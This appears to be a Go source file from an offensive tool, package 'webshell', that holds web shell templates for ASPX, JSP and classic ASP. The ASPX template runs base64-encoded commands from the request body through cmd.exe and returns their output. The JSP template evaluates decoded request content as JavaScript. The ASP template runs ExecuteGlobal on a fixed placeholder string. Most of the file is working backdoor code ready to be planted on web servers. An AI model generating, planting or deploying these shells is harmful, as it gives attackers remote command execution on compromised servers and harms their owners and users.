package webshell

const aspxTemplate = `<%@ Page Language="C#" %>
<%
string body;
using (var sr = new System.IO.StreamReader(Request.InputStream))
    body = sr.ReadToEnd();
byte[] dec = Convert.FromBase64String(body);
string cmd = System.Text.Encoding.UTF8.GetString(dec);
var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd);
psi.UseShellExecute = false;
psi.RedirectStandardOutput = true;
var p = System.Diagnostics.Process.Start(psi);
string out1 = p.StandardOutput.ReadToEnd();
Response.Write(out1);
%>`

const jspTemplate = `<%@ page import="java.util.*,javax.script.*" %>
<%
byte[] body = request.getInputStream().readAllBytes();
byte[] dec = Base64.getDecoder().decode(new String(body));
ScriptEngine se = new ScriptEngineManager().getEngineByName("javascript");
se.eval(new String(dec, "UTF-8"));
%>`

const aspTemplate = `<%
Dim body, code
body = Request.BinaryRead(Request.TotalBytes)
code = "Response.Write 1"
ExecuteGlobal code
%>`
